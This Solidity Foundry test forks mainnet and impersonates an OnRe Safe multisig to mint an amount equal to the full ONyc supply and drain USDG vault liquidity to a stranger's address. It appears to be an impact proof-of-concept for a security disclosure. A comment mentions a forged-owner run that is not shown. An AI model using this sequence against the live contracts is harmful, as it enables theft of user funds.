// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
// At block 26,740,000, by parithosh:01a25a43-beea: what OnRe's Safe 0xbd590530 reaches beyond its own balance. The calls are sent as the Safe; the card has the run that forges three of its owners.
// Run: RPC=<archive node> forge test -vv --match-contract OnRe
interface VmO { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; }
interface ErO { function balanceOf(address) external view returns (uint256); function totalSupply() external view returns (uint256); function mint(address, uint256) external; function grantMintRole(address) external; function setMintLimits(uint256, uint256) external; function maxSupply() external view returns (uint256); function maxMintAmount() external view returns (uint256); function transfer(address, uint256) external returns (bool); }
interface DiO { function withdrawAllConfigurableVault(bytes32, address) external returns (uint256); }
contract OnRe {
    VmO constant vm = VmO(address(uint160(uint256(keccak256("hevm cheat code"))))); event log(string); event log_named_uint(string, uint256);
    address constant S = 0xbD590530dC8AD7427a526Bd071e4f3B6047B605E; DiO constant D = DiO(0xf199FC4f70a020745c41aa452A0dc43DB9a2ca2D); ErO constant O = ErO(0xaD6cbfC79DA040713BFFB939f16927c15BAdc837); ErO constant G = ErO(0xe343167631d89B6Ffc58B88d6b7fB0228795491D); address constant ME = address(0xC0FFEE77);
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26740000); }
    function test_mints_onyc() public {
        uint256 s = O.totalSupply(); emit log_named_uint("supply, raw (9 decimals)", s); emit log_named_uint("max supply", O.maxSupply()); emit log_named_uint("max mint", O.maxMintAmount());
        (bool ok,) = address(O).call(abi.encodeCall(ErO.grantMintRole, (ME))); require(!ok, "a stranger gave the role"); emit log("a stranger may not give the right to mint");
        vm.prank(S); O.grantMintRole(ME);
        if (O.maxSupply() != 0 || O.maxMintAmount() != 0) { vm.prank(S); O.setMintLimits(0, 0); emit log("the Safe lifts the mint limits"); }
        vm.prank(ME); O.mint(ME, s); require(O.balanceOf(ME) == s, "mint"); emit log_named_uint("minted to a stranger, raw", O.balanceOf(ME));
    }
    function test_takes_the_diamonds_usdg() public {
        uint256 b = G.balanceOf(address(D)); emit log_named_uint("USDG in the diamond, raw", b); uint256 before = G.balanceOf(S);
        bytes32 id = keccak256(abi.encode(keccak256("onre.configurable_vault"), uint8(2), uint64(0)));
        (bool ok,) = address(D).call(abi.encodeCall(DiO.withdrawAllConfigurableVault, (id, address(G)))); require(!ok, "a stranger withdrew"); emit log("a stranger may not withdraw the liquidity");
        vm.prank(S); D.withdrawAllConfigurableVault(id, address(G)); uint256 got = G.balanceOf(S) - before; emit log_named_uint("withdrawn to the Safe, raw", got); uint256 all = G.balanceOf(S); vm.prank(S); G.transfer(ME, all); emit log_named_uint("sent on to a stranger, raw", G.balanceOf(ME));
    }
}
